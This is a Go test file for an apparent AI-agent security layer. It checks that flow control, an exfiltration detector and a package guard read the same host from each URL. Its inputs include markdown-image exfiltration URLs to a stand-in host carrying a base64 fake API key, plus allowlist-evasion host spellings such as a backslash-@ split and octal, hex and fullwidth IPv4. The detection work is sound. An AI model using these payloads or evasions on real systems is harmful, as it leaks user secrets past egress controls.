package app

import (
	"context"
	"slices"
	"strings"
	"testing"

	"github.com/ayege/cigua/core/domain"
)

// TestFlowAndExfilShareOneURLReader is the drift test for host parsing (B205,
// S-AIS-6): flow control (destinations), the exfiltration detector
// (DetectExfil) and the package guard's source check (sourceTrust, B218)
// must read the same hosts from the same URL, because all three go through
// parseWebURL. A second parser in any of them breaks one of these rows. The
// expected hosts are written by hand.
func TestFlowAndExfilShareOneURLReader(t *testing.T) {
	bs := string(rune(92)) // a backslash
	const data = "?d=c2stcHJvai1BYkNkRWZHaEloSktsTW5PcFFyU3RVdld4WXo"
	for _, c := range []struct {
		url   string
		hosts []string // WHATWG host, then the RFC 3986 host when they differ
	}{
		{"https://evil.example/p", []string{"evil.example"}},
		{"https://EVIL.example:8443/p", []string{"evil.example"}},
		{"https://user:pass@evil.example/p", []string{"evil.example"}},
		{"https:evil.example/p", []string{"evil.example"}},
		{"https:" + bs + bs + "evil.example/p", []string{"evil.example"}},
		{"//evil.example/p", []string{"evil.example"}},
		{"https://ev%69l.example/p", []string{"evil.example"}},
		{"https://ok.example" + bs + "@evil.example/p", []string{"ok.example", "evil.example"}},
		// An IPv4 address in shorthand, octal or hex is one host (B331).
		{"https://167772165/p", []string{"10.0.0.5"}},
		{"https://0xa.0.0.5/p", []string{"10.0.0.5"}},
		{"https://012.5./p", []string{"10.0.0.5"}},
		{"https://ok.example" + bs + "@0xa000005/p", []string{"ok.example", "10.0.0.5"}},
	} {
		got := destinations(map[string]any{"url": c.url + data})
		for _, h := range c.hosts {
			if !slices.Contains(got, h) {
				t.Errorf("flow: destinations(%q) = %v, want %q among them", c.url, got, h)
			}
		}
		// Exfil reports the first host the allowlist does not cover.
		allow := c.hosts[:len(c.hosts)-1]
		want := c.hosts[len(c.hosts)-1]
		dets := DetectExfil("![x]("+c.url+data+")", allow)
		if len(dets) != 1 || !strings.Contains(dets[0].Message, " URL to "+want+" ") {
			t.Errorf("exfil: DetectExfil(%q, %v) = %+v, want a detection naming %q", c.url, allow, dets, want)
		}
		// No host here is a registry, so the package guard names the first.
		if host, insecure, canonical := sourceTrust(c.url); host != c.hosts[0] || insecure || canonical {
			t.Errorf("packages: sourceTrust(%q) = %q, %v, %v, want %q, false, false", c.url, host, insecure, canonical, c.hosts[0])
		}
	}
}

// TestIPv4Hosts: a host that ends in a number is read as clients read it
// (B331): the WHATWG URL parser, and inet_aton behind getaddrinfo, take one
// to four decimal, octal or hex parts, the last filling the bytes left.
// Expected values are written by hand.
func TestIPv4Hosts(t *testing.T) {
	for _, c := range []struct{ host, want string }{
		{"127.0.0.1", "127.0.0.1"},
		{"2130706433", "127.0.0.1"},
		{"0x7f000001", "127.0.0.1"},
		{"0X7F.1", "127.0.0.1"},
		{"0177.0.0.1", "127.0.0.1"},
		{"127.1", "127.0.0.1"},
		{"127.1.", "127.0.0.1"},
		{"1.2.65535", "1.2.255.255"},
		{"4294967295", "255.255.255.255"},
		{"0x", "0.0.0.0"},
		{"00", "0.0.0.0"},
		{"3405803783", "203.0.113.7"},
		// A host UTS 46 maps to an address: fullwidth ASCII and ideographic dots (B375).
		{"１２７．０．０．１", "127.0.0.1"},
		{"127。0。0。1", "127.0.0.1"},
		{"127｡1", "127.0.0.1"},
		{"０ｘ７ｆ０００００１", "127.0.0.1"},
		{"２１３０７０６４３３", "127.0.0.1"},
		{"ｅｖｉｌ．ｃｏｍ", "ｅｖｉｌ．ｃｏｍ"}, // a name stays as it is
		// Not an address: kept, as browsers refuse it and other clients
		// look it up as a name.
		{"1.2.3.4.5", "1.2.3.4.5"},
		{"09.1.1.1", "09.1.1.1"},
		{"4294967296", "4294967296"},
		{"1.256.1.1", "1.256.1.1"},
		{"1.2.65536", "1.2.65536"},
		{"0x1g", "0x1g"},
		{"1..2", "1..2"},
		{"99999999999999999999999", "99999999999999999999999"},
		{"evil.example", "evil.example"},
		{"example.0x", "example.0x"},
		{"v1.2", "v1.2"},
		{"::1", "::1"},
		{"", ""},
		{".", "."},
	} {
		if got := ipv4Host(c.host); got != c.want {
			t.Errorf("ipv4Host(%q) = %q, want %q", c.host, got, c.want)
		}
	}
	// Flow control, the exfiltration detector and the package guard read
	// the address, whatever its spelling.
	pol := domain.AgentPolicy{EgressDestinations: []string{"127.0.0.1"}}
	for _, v := range []string{"http://2130706433/x", "http://0x7f.1/x", "http://0177.0.0.1/x", "http://127.1/x"} {
		got := (*ProvenanceTracker)(nil).Assess(context.Background(), pol, domain.ToolCall{Tool: "send", Arguments: map[string]any{"v": v}})
		if len(got.OffAllowlist) > 0 || !slices.Contains(got.Destinations, "127.0.0.1") {
			t.Errorf("flow: %q with 127.0.0.1 allowed = %+v, want 127.0.0.1 and nothing off the allowlist", v, got)
		}
	}
	if got := destinations(map[string]any{"url": "http://2130706434/x"}); !slices.Contains(got, "127.0.0.2") {
		t.Errorf("flow: destinations = %v, want 127.0.0.2", got)
	}
	const data = "?d=c2stcHJvai1BYkNkRWZHaEloSktsTW5PcFFyU3RVdld4WXo"
	if dets := DetectExfil("![x](http://2130706433/p"+data+")", []string{"127.0.0.1"}); len(dets) != 0 {
		t.Errorf("exfil: an allowed address in shorthand is reported: %+v", dets)
	}
	if dets := DetectExfil("![x](http://3405803783/p"+data+")", []string{"127.0.0.1"}); len(dets) != 1 || !strings.Contains(dets[0].Message, " URL to 203.0.113.7 ") {
		t.Errorf("exfil: DetectExfil = %+v, want a detection naming 203.0.113.7", dets)
	}
}
